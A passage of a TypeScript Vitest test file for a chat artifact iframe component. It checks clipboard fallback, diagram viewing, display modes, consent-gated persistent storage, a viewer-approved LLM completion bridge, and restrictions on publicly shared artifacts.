    const nowSpy = vi.spyOn(Date, 'now').mockReturnValue(10_000)
    const { wrapper, connection } = await mountFrame()
    const runtime = connectRuntime(connection)

    await initialize(runtime)
    activateFrame(connection)
    clipboardMock
      .mockResolvedValueOnce({ copied: false, reason: 'gesture-required' })
      .mockResolvedValueOnce({ copied: true })

    const request = runtime.request(METHODS.clipboardWrite, {
      text: 'one',
      userActivation: true,
    })

    await waitForPort()

    const copyButton = wrapper.get('[data-testid="artifact-copy-fallback-copy"]')

    nowSpy.mockReturnValue(10_400)
    await copyButton.trigger('click', { detail: 0 })
    await flushPromises()

    expect(clipboardMock).toHaveBeenCalledTimes(1)
    expect(wrapper.find('[data-testid="artifact-copy-fallback"]').exists())
      .toBe(true)

    nowSpy.mockReturnValue(10_600)
    await copyButton.trigger('click', { detail: 0 })

    await expect(request).resolves.toEqual({ copied: true })
    expect(clipboardMock).toHaveBeenCalledTimes(2)
    nowSpy.mockRestore()
  })

  it('opens the chat diagram viewer with the received source', async () => {
    const { wrapper, connection } = await mountFrame()
    const runtime = connectRuntime(connection)

    await initialize(runtime)
    activateFrame(connection)
    expect(wrapper.find('[data-testid="mermaid-viewer-stub"]').exists())
      .toBe(false)

    await expect(runtime.request(METHODS.openDiagramViewer, {
      source: 'graph TD\n  A --> B',
      userActivation: true,
    })).resolves.toEqual({})
    await vi.waitFor(() => {
      expect(wrapper.find('[data-testid="mermaid-viewer-stub"]').exists())
        .toBe(true)
    })

    const viewer = wrapper.findComponent({ name: 'MermaidViewerStub' })

    expect(viewer.exists()).toBe(true)
    expect(viewer.props('source')).toBe('graph TD\n  A --> B')
    expect(viewer.props('open')).toBe(true)
  })

  it('switches the docked panel to full width on request', async () => {
    const { connection } = await mountFrame()
    const notifications: Array<[string, unknown]> = []
    const runtime = connectRuntime(connection, (method, params) => {
      notifications.push([method, params])
    })

    await initialize(runtime)
    activateFrame(connection)

    await expect(runtime.request(METHODS.requestDisplayMode, {
      mode: 'fullscreen',
      userActivation: true,
    })).resolves.toEqual({ displayMode: 'fullscreen' })
    expect(toggleFullWidth).toHaveBeenCalledTimes(1)
    expect(isFullWidth.value).toBe(true)

    await waitForPort()
    expect(notifications).toContainEqual([
      METHODS.hostContextChanged,
      { displayMode: 'fullscreen' },
    ])

    await expect(runtime.request(METHODS.requestDisplayMode, {
      mode: 'panel',
      userActivation: true,
    })).resolves.toEqual({ displayMode: 'panel' })
    expect(isFullWidth.value).toBe(false)
  })

  it('keeps the bottom sheet as it is on a display mode request',
    async () => {
      layout.value = 'sheet'

      const { connection } = await mountFrame()
      const runtime = connectRuntime(connection)

      await initialize(runtime)
      activateFrame(connection)

      await expect(runtime.request(METHODS.requestDisplayMode, {
        mode: 'panel',
        userActivation: true,
      })).resolves.toEqual({ displayMode: 'fullscreen' })
      expect(toggleFullWidth).not.toHaveBeenCalled()
    })

  it('destroys the port and the iframe on unmount', async () => {
    const { wrapper, connection } = await mountFrame()

    connectRuntime(connection)
    wrapper.unmount()

    expect(connection.element.isConnected).toBe(false)
  })
})

describe('ChatArtifactFrame storage capability', () => {
  const PERSISTENT_CAPABILITIES = { storage: 'persistent', complete: false }
  const MEMORY_CAPABILITIES = { storage: 'memory', complete: false }

  function allowStorage() {
    loggedIn.value = true
    storageFeature.value = { enabled: true, active: true, variant: null }
    fetchMock.mockResolvedValue({
      items: [{ key: 'score', value: 3 }],
      keys: 1,
      bytes: 1,
    })
  }

  async function capabilitiesOf(connection: CapturedConnection) {
    const runtime = connectRuntime(connection)
    const result = await initialize(runtime)

    return { runtime, capabilities: result.hostContext.capabilities }
  }

  it('keeps the frame and what was entered when the viewer consents',
    async () => {
      allowStorage()
      hasStorageConsent.value = false

      const { wrapper, connection } = await mountFrame()
      const { runtime, capabilities } = await capabilitiesOf(connection)

      expect(consentLoad).toHaveBeenCalled()
      expect(capabilities).toEqual(PERSISTENT_CAPABILITIES)

      await runtime.request(METHODS.storageSet, { key: 'score', value: 7 })

      expect(fetchMock).not.toHaveBeenCalled()
      expect(wrapper.emitted('storage-change')).toEqual([
        [{ persistent: false, keys: 0, bytes: 0 }],
      ])

      fetchMock.mockReset()
      fetchMock.mockResolvedValueOnce({ items: [], keys: 0, bytes: 0 })
      fetchMock.mockResolvedValueOnce({ keys: 1, bytes: 1 })
      hasStorageConsent.value = true
      await flushPromises()

      expect(captured).toHaveLength(1)
      expect(fetchMock).toHaveBeenLastCalledWith(
        '/api/v1/artifacts/art_1/storage/score',
        { method: 'PUT', body: { value: 7 } },
      )
      await expect(runtime.request(METHODS.storageGet, { key: 'score' }))
        .resolves.toEqual({ value: 7 })
      expect(wrapper.emitted('storage-change')!.at(-1)).toEqual([
        { persistent: true, keys: 1, bytes: 1 },
      ])
    })

  it('opens the progress that the server already has after the consent',
    async () => {
      allowStorage()
      hasStorageConsent.value = false

      const { connection } = await mountFrame()
      const { runtime } = await capabilitiesOf(connection)

      await runtime.request(METHODS.storageSet, { key: 'score', value: 0 })
      hasStorageConsent.value = true
      await flushPromises()

      expect(captured).toHaveLength(2)
      expect(fetchMock.mock.calls.every(([, options]) => {
        return !options.method
      })).toBe(true)

      const remounted = await capabilitiesOf(captured[1]!)

      await expect(remounted.runtime.request(METHODS.storageGet, {
        key: 'score',
      })).resolves.toEqual({ value: 3 })
    })

  it('says so when the entered values could not be saved', async () => {
    allowStorage()
    hasStorageConsent.value = false

    await mountFrame()
    fetchMock.mockRejectedValue(new Error('Offline'))
    hasStorageConsent.value = true
    await flushPromises()

    expect(captured).toHaveLength(1)
    expect(errorMessageMock).toHaveBeenCalledWith(
      'Could not save your progress',
      expect.any(String),
    )
  })

  it('starts again without the values when the consent is withdrawn',
    async () => {
      allowStorage()
      await mountFrame()
      fetchMock.mockClear()
      hasStorageConsent.value = false
      await flushPromises()

      expect(captured).toHaveLength(2)
      expect(fetchMock).not.toHaveBeenCalled()

      const { runtime } = await capabilitiesOf(captured[1]!)

      await expect(runtime.request(METHODS.storageGet, { key: 'score' }))
        .resolves.toEqual({ value: null })
    })

  it('waits for the consent state before the frame starts', async () => {
    let finishLoad = () => {}

    allowStorage()
    consentLoad.mockImplementationOnce(() => {
      return new Promise<void>((resolve) => {
        finishLoad = resolve
      })
    })

    await expect(mountFrame()).rejects.toThrow('did not connect')

    expect(captured).toHaveLength(0)

    finishLoad()
    await flushPromises()

    expect(captured).toHaveLength(1)
  })

  it('advertises memory storage to a signed-out viewer', async () => {
    storageFeature.value = { enabled: true, active: true, variant: null }

    const { wrapper, connection } = await mountFrame()
    const { capabilities } = await capabilitiesOf(connection)

    expect(capabilities).toEqual(MEMORY_CAPABILITIES)
    expect(connection.handlers.storage).toBeUndefined()
    expect(wrapper.emitted('storage-change')).toEqual([
      [{ persistent: false, keys: 0, bytes: 0 }],
    ])
    expect(fetchMock).not.toHaveBeenCalled()
  })

  it('advertises memory storage when the artifacts.storage flag is off',
    async () => {
      loggedIn.value = true

      const { connection } = await mountFrame()
      const { capabilities } = await capabilitiesOf(connection)

      expect(capabilities).toEqual(MEMORY_CAPABILITIES)
      expect(connection.handlers.storage).toBeUndefined()
      expect(fetchMock).not.toHaveBeenCalled()
    })

  it('advertises memory storage for an artifact from a shared chat',
    async () => {
      allowStorage()

      const { wrapper, connection } = await mountFrame({ source: 'shared' })
      const { capabilities } = await capabilitiesOf(connection)

      expect(capabilities).toEqual(MEMORY_CAPABILITIES)
      expect(connection.handlers.storage).toBeUndefined()
      expect(wrapper.emitted('storage-change')).toEqual([
        [{ persistent: false, keys: 0, bytes: 0 }],
      ])
      expect(fetchMock).not.toHaveBeenCalled()
    })

  it('keeps values in the page while there is no artifact id', async () => {
    allowStorage()

    const { connection } = await mountFrame({ artifactId: null })
    const { runtime } = await capabilitiesOf(connection)

    await runtime.request(METHODS.storageSet, { key: 'score', value: 1 })

    await expect(runtime.request(METHODS.storageGet, { key: 'score' }))
      .resolves.toEqual({ value: 1 })
    expect(fetchMock).not.toHaveBeenCalled()
  })

  it('starts again with an empty draft for another artifact', async () => {
    allowStorage()
    hasStorageConsent.value = false

    const { wrapper, connection } = await mountFrame()
    const { runtime } = await capabilitiesOf(connection)

    await runtime.request(METHODS.storageSet, { key: 'score', value: 1 })
    await wrapper.setProps({ artifactId: 'art_2' })
    await flushPromises()

    expect(captured).toHaveLength(2)

    const other = await capabilitiesOf(captured[1]!)

    await expect(other.runtime.request(METHODS.storageGet, { key: 'score' }))
      .resolves.toEqual({ value: null })
  })

  it('answers storage requests with method-not-found in memory mode',
    async () => {
      const { connection } = await mountFrame()
      const { runtime } = await capabilitiesOf(connection)

      await expect(runtime.request(METHODS.storageGet, { key: 'score' }))
        .rejects.toMatchObject({ code: ERROR_CODES.methodNotFound })
      await expect(runtime.request(METHODS.storageSet, {
        key: 'score',
        value: 1,
      })).rejects.toMatchObject({ code: ERROR_CODES.methodNotFound })
    })

  it('advertises persistent storage to a signed-in owner with the flag on',
    async () => {
      allowStorage()

      const { connection } = await mountFrame({ source: 'owner' })
      const { capabilities } = await capabilitiesOf(connection)

      expect(capabilities).toEqual(PERSISTENT_CAPABILITIES)
      expect(connection.handlers.storage).toBeDefined()
    })

  it('treats a missing source as the owner', async () => {
    allowStorage()

    const { connection } = await mountFrame()
    const { capabilities } = await capabilitiesOf(connection)

    expect(capabilities).toEqual(PERSISTENT_CAPABILITIES)
    expect(connection.handlers.storage).toBeDefined()
  })

  it('loads the saved progress at mount and reports the totals',
    async () => {
      allowStorage()

      const { wrapper } = await mountFrame()

      await flushPromises()

      expect(fetchMock).toHaveBeenCalledTimes(1)
      expect(fetchMock).toHaveBeenCalledWith(
        '/api/v1/artifacts/art_1/storage',
        {},
      )
      expect(wrapper.emitted('storage-change')).toEqual([
        [{ persistent: true, keys: 1, bytes: 1 }],
      ])
    })

  it('serves storage requests from the runtime through the session',
    async () => {
      allowStorage()

      const { connection } = await mountFrame()
      const { runtime } = await capabilitiesOf(connection)

      await expect(runtime.request(METHODS.storageGet, { key: 'score' }))
        .resolves.toEqual({ value: 3 })
      await expect(runtime.request(METHODS.storageList, {}))
        .resolves.toEqual({ keys: ['score'] })
      expect(fetchMock).toHaveBeenCalledTimes(1)
    })

  it('maps a refused storage load to a runtime error without breaking '
    + 'the frame', async () => {
    allowStorage()
    fetchMock.mockRejectedValue(Object.assign(new Error('Forbidden'), {
      statusCode: 403,
      data: { data: { reason: 'legal-consent' } },
    }))

    const { wrapper, connection } = await mountFrame()
    const { runtime } = await capabilitiesOf(connection)

    await expect(runtime.request(METHODS.storageGet, { key: 'score' }))
      .rejects.toMatchObject({ code: ERROR_CODES.consentRequired })
    expect(wrapper.emitted('ready')).toHaveLength(1)
  })

  it('remounts the frame when storage becomes available after mount',
    async () => {
      const { connection } = await mountFrame()

      expect(connection.handlers.storage).toBeUndefined()
      allowStorage()
      await flushPromises()

      expect(captured).toHaveLength(2)

      const { capabilities } = await capabilitiesOf(captured.at(-1)!)

      expect(capabilities).toEqual(PERSISTENT_CAPABILITIES)
      expect(captured.at(-1)!.handlers.storage).toBeDefined()
    })

  it('remounts the frame when the viewer signs out', async () => {
    allowStorage()

    await mountFrame()
    loggedIn.value = false
    await flushPromises()

    expect(captured).toHaveLength(2)
    expect(captured.at(-1)!.handlers.storage).toBeUndefined()
  })

  it('remounts with a new session for another artifact in persistent mode',
    async () => {
      allowStorage()

      const { wrapper } = await mountFrame()

      await wrapper.setProps({ artifactId: 'art_2' })
      await flushPromises()

      expect(captured).toHaveLength(2)
      expect(fetchMock).toHaveBeenLastCalledWith(
        '/api/v1/artifacts/art_2/storage',
        {},
      )
    })

  it('keeps the frame of a streamed artifact when it gets its id',
    async () => {
      allowStorage()
      fetchMock.mockResolvedValue({ items: [], keys: 0, bytes: 0 })

      const { wrapper, connection } = await mountFrame({ artifactId: null })

      await capabilitiesOf(connection)
      await wrapper.setProps({ artifactId: 'art_1' })
      await flushPromises()

      expect(captured).toHaveLength(1)
      expect(fetchMock).toHaveBeenCalledWith(
        '/api/v1/artifacts/art_1/storage',
        {},
      )
    })

  it('logs one open when a streamed artifact gets its id and remounts',
    async () => {
      allowStorage()

      const { wrapper, connection } = await mountFrame({ artifactId: null })

      await capabilitiesOf(connection)
      await wrapper.setProps({ artifactId: 'art_1' })
      await flushPromises()

      expect(captured).toHaveLength(2)

      await capabilitiesOf(captured.at(-1)!)

      expect(infoMock).toHaveBeenCalledTimes(1)
    })

  it('logs nothing when telemetry is off', async () => {
    const { connection } = await mountFrame({ telemetryOff: true })

    await capabilitiesOf(connection)

    expect(infoMock).not.toHaveBeenCalled()
  })

  it('keeps the frame for another artifact id in memory mode', async () => {
    const { wrapper } = await mountFrame()

    await wrapper.setProps({ artifactId: 'art_2' })
    await flushPromises()

    expect(captured).toHaveLength(1)
  })
})

describe('ChatArtifactFrame bridge capability', () => {
  const BRIDGE_INFO = {
    models: [
      {
        id: 'gpt-6-luna',
        name: 'GPT-6 Luna',
        providerId: 'openai',
        providerName: 'OpenAI',
        inputPricePerMillion: 0.1,
        outputPricePerMillion: 0.5,
      },
    ],
    defaultModelId: 'gpt-6-luna',
    remaining: { hour: 30, day: 200 },
    limits: { hour: 30, day: 200 },
  }

  function allowBridge() {
    loggedIn.value = true
    bridgeFeature.value = { enabled: true, active: true, variant: null }
    fetchMock.mockImplementation(async (url: string) => {
      if (url.endsWith('/bridge')) {
        return BRIDGE_INFO
      }

      if (url.endsWith('/complete')) {
        return {
          text: 'Plants make sugar',
          modelId: 'gpt-6-luna',
          usage: { inputTokens: 5, outputTokens: 4 },
          costUsd: 0.000001,
          remaining: { hour: 29, day: 199 },
        }
      }

      return { items: [], keys: 0, bytes: 0 }
    })
  }

  async function capabilitiesOf(connection: CapturedConnection) {
    const runtime = connectRuntime(connection)
    const result = await initialize(runtime)

    return { runtime, capabilities: result.hostContext.capabilities }
  }

  function findBridgeElement(testId: string): HTMLElement | null {
    return document.body.querySelector(`[data-testid="${testId}"]`)
  }

  function modelCalls(suffix: string) {
    return fetchMock.mock.calls.filter(([url]) => {
      return String(url).endsWith(suffix)
    })
  }

  async function waitForBridgeModal() {
    await vi.waitFor(() => {
      expect(findBridgeElement('artifact-bridge-allow')).not.toBeNull()
    })
    await flushPromises()
  }

  function pressPointerClick(element: HTMLElement | null) {
    element?.dispatchEvent(new MouseEvent('pointerdown', { bubbles: true }))
    element?.dispatchEvent(
      new MouseEvent('click', { bubbles: true, detail: 1 }),
    )
  }

  async function waitForArmedAllow() {
    await vi.waitFor(() => {
      expect(findBridgeElement('artifact-bridge-allow')
        ?.hasAttribute('disabled')).toBe(false)
    })
    vi.setSystemTime(Date.now() + 1000)
  }

  beforeEach(() => {
    vi.spyOn(HTMLDialogElement.prototype, 'showModal')
      .mockImplementation(() => {})
    vi.spyOn(HTMLDialogElement.prototype, 'close')
      .mockImplementation(() => {})
  })

  afterEach(() => {
    vi.restoreAllMocks()
    vi.useRealTimers()
  })

  it('does not offer completions to a signed-out viewer', async () => {
    bridgeFeature.value = { enabled: true, active: true, variant: null }

    const { connection } = await mountFrame()
    const { capabilities } = await capabilitiesOf(connection)

    expect(capabilities.complete).toBe(false)
    expect(connection.handlers.complete).toBeUndefined()
  })

  it('does not offer completions when the artifacts.llm-bridge flag is off',
    async () => {
      loggedIn.value = true
      storageFeature.value = { enabled: true, active: true, variant: null }

      const { connection } = await mountFrame()
      const { capabilities } = await capabilitiesOf(connection)

      expect(capabilities.complete).toBe(false)
      expect(connection.handlers.complete).toBeUndefined()
    })

  it('does not offer completions for an artifact from a shared chat',
    async () => {
      allowBridge()

      const { connection } = await mountFrame({ source: 'shared' })
      const { capabilities } = await capabilitiesOf(connection)

      expect(capabilities.complete).toBe(false)
      expect(connection.handlers.complete).toBeUndefined()
    })

  it('does not offer completions without an artifact id', async () => {
    allowBridge()

    const { connection } = await mountFrame({ artifactId: null })
    const { capabilities } = await capabilitiesOf(connection)

    expect(capabilities.complete).toBe(false)
    expect(connection.handlers.complete).toBeUndefined()
  })

  it('offers completions to a signed-in owner with the flag on', async () => {
    allowBridge()

    const { connection } = await mountFrame()
    const { capabilities } = await capabilitiesOf(connection)

    expect(capabilities).toEqual({ storage: 'memory', complete: true })
    expect(connection.handlers.complete).toBeTypeOf('function')
  })

  it('treats a missing source as the owner', async () => {
    allowBridge()

    const { connection } = await mountFrame({ source: undefined })
    const { capabilities } = await capabilitiesOf(connection)

    expect(capabilities.complete).toBe(true)
  })

  it('offers persistent storage and completions together', async () => {
    allowBridge()
    storageFeature.value = { enabled: true, active: true, variant: null }

    const { connection } = await mountFrame()
    const { capabilities } = await capabilitiesOf(connection)

    expect(capabilities).toEqual({ storage: 'persistent', complete: true })
  })

  it('answers method-not-found for a completion without the capability',
    async () => {
      const { connection } = await mountFrame()
      const { runtime } = await capabilitiesOf(connection)

      await expect(runtime.request(METHODS.complete, { prompt: 'Hi' }))
        .rejects.toMatchObject({ code: ERROR_CODES.methodNotFound })
    })

  it('does not load the models or call the model at mount', async () => {
    allowBridge()

    const { connection } = await mountFrame()

    await capabilitiesOf(connection)
    await flushPromises()

    expect(fetchMock).not.toHaveBeenCalled()
    expect(findBridgeElement('artifact-bridge-modal')).toBeNull()
  })

  it('asks the viewer first and answers the runtime after Allow',
    async () => {
      vi.useFakeTimers({ toFake: ['Date'] })
      allowBridge()

      const { connection } = await mountFrame()
      const { runtime } = await capabilitiesOf(connection)
      const pending = runtime.request(METHODS.complete, {
        prompt: 'Explain photosynthesis',
        system: 'Be brief',
        maxOutputTokens: 200,
      })

      await waitForBridgeModal()

      expect(findBridgeElement('artifact-bridge-prompt')?.textContent)
        .toBe('Explain photosynthesis')
      expect(findBridgeElement('artifact-bridge-system')?.textContent)
        .toContain('Be brief')
      expect(modelCalls('/complete')).toHaveLength(0)

      pressPointerClick(findBridgeElement('artifact-bridge-allow'))
      await flushPromises()

      expect(modelCalls('/complete')).toHaveLength(0)

      await waitForArmedAllow()
      pressPointerClick(findBridgeElement('artifact-bridge-allow'))

      await expect(pending).resolves.toEqual({ text: 'Plants make sugar' })

      const [completeCall] = modelCalls('/complete')

      expect(completeCall![0]).toBe('/api/v1/artifacts/art_1/complete')
      expect(completeCall![1].body).toEqual({
        prompt: 'Explain photosynthesis',
        system: 'Be brief',
        modelId: 'gpt-6-luna',
        maxOutputTokens: 200,
      })
      await vi.waitFor(() => {
        expect(findBridgeElement('artifact-bridge-modal')).toBeNull()
      })
    })

  it('rejects the runtime as declined when the viewer cancels',
    async () => {
      allowBridge()

      const { connection } = await mountFrame()
      const { runtime } = await capabilitiesOf(connection)
      const pending = runtime.request(METHODS.complete, { prompt: 'Hi' })

      await waitForBridgeModal()
      pressPointerClick(findBridgeElement('artifact-bridge-cancel'))

      await expect(pending).rejects.toMatchObject({
        code: ERROR_CODES.declinedByViewer,
      })
      expect(modelCalls('/complete')).toHaveLength(0)
    })

  it('closes the open modal when the frame is removed', async () => {
    allowBridge()

    const { wrapper, connection } = await mountFrame()
    const { runtime } = await capabilitiesOf(connection)
    const pending = runtime.request(METHODS.complete, { prompt: 'Hi' })

    pending.catch(() => {})
    await waitForBridgeModal()
    wrapper.unmount()

    expect(findBridgeElement('artifact-bridge-modal')).toBeNull()
    expect(modelCalls('/complete')).toHaveLength(0)
  })

  it('refuses a second completion while the first one waits', async () => {
    allowBridge()

    const { connection } = await mountFrame()
    const { runtime } = await capabilitiesOf(connection)
    const first = runtime.request(METHODS.complete, { prompt: 'First' })

    await waitForBridgeModal()

    await expect(runtime.request(METHODS.complete, { prompt: 'Second' }))
      .rejects.toMatchObject({ code: ERROR_CODES.rateLimited })

    pressPointerClick(findBridgeElement('artifact-bridge-cancel'))
    await expect(first).rejects.toMatchObject({
      code: ERROR_CODES.declinedByViewer,
    })
  })

  it('rejects a completion with invalid params before asking the viewer',
    async () => {
      allowBridge()

      const { connection } = await mountFrame()
      const { runtime } = await capabilitiesOf(connection)

      await expect(runtime.request(METHODS.complete, {
        prompt: 'Hi',
        system: 'x'.repeat(2001),
      })).rejects.toMatchObject({ code: ERROR_CODES.invalidParams })
      expect(findBridgeElement('artifact-bridge-modal')).toBeNull()
    })

  it('remounts the frame when completions become available after mount',
    async () => {
      const { connection } = await mountFrame()

      expect(connection.handlers.complete).toBeUndefined()
      allowBridge()
      await flushPromises()

      expect(captured).toHaveLength(2)

      const { capabilities } = await capabilitiesOf(captured.at(-1)!)

      expect(capabilities.complete).toBe(true)
      expect(captured.at(-1)!.handlers.complete).toBeTypeOf('function')
    })

  it('remounts the frame when the flag turns off', async () => {
    allowBridge()

    await mountFrame()
    bridgeFeature.value = { enabled: true, active: false, variant: null }
    await flushPromises()

    expect(captured).toHaveLength(2)
    expect(captured.at(-1)!.handlers.complete).toBeUndefined()
  })

  it('remounts the frame when the viewer signs out', async () => {
    allowBridge()

    await mountFrame()
    loggedIn.value = false
    await flushPromises()

    expect(captured).toHaveLength(2)
    expect(captured.at(-1)!.handlers.complete).toBeUndefined()
  })

  it('remounts with the new artifact id for another artifact', async () => {
    allowBridge()

    const { wrapper } = await mountFrame()

    await wrapper.setProps({ artifactId: 'art_2' })
    await flushPromises()

    expect(captured).toHaveLength(2)

    const { runtime } = await capabilitiesOf(captured.at(-1)!)
    const pending = runtime.request(METHODS.complete, { prompt: 'Hi' })

    await waitForBridgeModal()

    expect(fetchMock).toHaveBeenCalledWith('/api/v1/artifacts/art_2/bridge')

    pressPointerClick(findBridgeElement('artifact-bridge-cancel'))
    await expect(pending).rejects.toBeDefined()
  })

  it('keeps the frame for another artifact id when completions are off',
    async () => {
      const { wrapper } = await mountFrame()

      await wrapper.setProps({ artifactId: 'art_2' })
      await flushPromises()

      expect(captured).toHaveLength(1)
    })
})

describe('ChatArtifactFrame through a public link', () => {
  function mountPublicShare(props: Record<string, unknown> = {}) {
    return mountFrame({
      source: 'public-share',
      displayModeOverride: 'fullscreen',
      ...props,
    })
  }

  async function hostContextOf(connection: CapturedConnection) {
    const runtime = connectRuntime(connection)
    const result = await initialize(runtime)

    return { runtime, hostContext: result.hostContext }
  }

  function storageAndBridgeCalls() {
    return fetchMock.mock.calls.filter(([url]) => {
      return /\/(storage|bridge|complete)(\/|$)/.test(String(url))
    })
  }

  beforeEach(() => {
    fetchMock.mockResolvedValue({ items: [], keys: 0, bytes: 0 })
  })

  it('never reaches the server for an anonymous viewer', async () => {
    storageFeature.value = { enabled: true, active: true, variant: null }
    bridgeFeature.value = { enabled: true, active: true, variant: null }

    const { connection } = await mountPublicShare()
    const { runtime, hostContext } = await hostContextOf(connection)

    expect(hostContext.capabilities).toEqual({
      storage: 'memory',
      complete: false,
    })
    expect(connection.handlers.storage).toBeUndefined()
    expect(connection.handlers.complete).toBeUndefined()

    await expect(runtime.request(METHODS.storageSet, {
      key: 'score',
      value: 1,
    })).rejects.toBeDefined()
    await expect(runtime.request(METHODS.complete, { prompt: 'Hi' }))
      .rejects.toBeDefined()
    await flushPromises()

    expect(storageAndBridgeCalls()).toHaveLength(0)
  })

  it('uses the display mode the page asks for', async () => {
    layout.value = 'docked'
    isFullWidth.value = false

    const { connection } = await mountPublicShare()
    const { hostContext } = await hostContextOf(connection)

    expect(hostContext.displayMode).toBe('fullscreen')
  })

  it('keeps memory storage and no completions for a signed-in viewer '
    + 'with both flags on', async () => {
    loggedIn.value = true
    storageFeature.value = { enabled: true, active: true, variant: null }
    bridgeFeature.value = { enabled: true, active: true, variant: null }

    const { connection } = await mountPublicShare()
    const { hostContext } = await hostContextOf(connection)

    expect(hostContext.capabilities).toEqual({
      storage: 'memory',
      complete: false,
    })
    expect(connection.handlers.storage).toBeUndefined()
    expect(connection.handlers.complete).toBeUndefined()
    expect(fetchMock).not.toHaveBeenCalledWith(
      '/api/v1/artifacts/art_1/storage',
      expect.anything(),
    )
    expect(storageAndBridgeCalls()).toHaveLength(0)
  })

  it('keeps memory storage when the viewer lacks the storage flag',
    async () => {
      loggedIn.value = true

      const { connection } = await mountPublicShare()
      const { hostContext } = await hostContextOf(connection)

      expect(hostContext.capabilities.storage).toBe('memory')
      expect(storageAndBridgeCalls()).toHaveLength(0)
    })
})
